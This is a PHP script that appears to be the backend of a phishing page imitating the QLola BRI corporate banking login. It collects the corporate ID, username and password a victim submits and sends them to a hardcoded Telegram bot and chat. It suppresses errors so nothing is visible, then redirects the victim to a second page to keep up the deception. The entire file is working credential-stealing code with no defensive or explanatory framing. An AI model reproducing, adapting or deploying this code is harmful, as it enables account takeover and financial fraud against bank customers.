<?php
// Matikan laporan error agar tidak mengganggu header redirect
error_reporting(0);
ini_set('display_errors', 0);

$token   = '9025313460:AAFK3nXfz6sfDv5MtjC1y5DLduSeu0vPzmo';
$chat_id = '8555026746';

$corp = $_POST['corporateId'] ?? '-';
$user = $_POST['username'] ?? '-';
$pass = $_POST['password'] ?? '-';

$msg  = "🔐 *Login QLola BRI*\n";
$msg .= "━━━━━━━━━━━━━━━\n";
$msg .= "*Corporate ID:* `$corp`\n";
$msg .= "*User ID:* `$user`\n";
$msg .= "*Password:* `$pass`\n";
$msg .= "━━━━━━━━━━━━━━━\n";
$msg .= "*Waktu:* " . date('d-m-Y H:i:s');

$url = "https://api.telegram.org/bot$token/sendMessage";
$data = [
    'chat_id'    => $chat_id,
    'text'       => $msg,
    'parse_mode' => 'Markdown'
];

// Kirim ke Telegram (pakai file_get_contents agar lebih simpel & tanpa warning)
$options = [
    'http' => [
        'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
        'method'  => 'POST',
        'content' => http_build_query($data),
        'ignore_errors' => true
    ]
];
$context  = stream_context_create($options);
@file_get_contents($url, false, $context);

// Redirect ke halaman 2.html
header('Location: 2.html');
exit;
?>
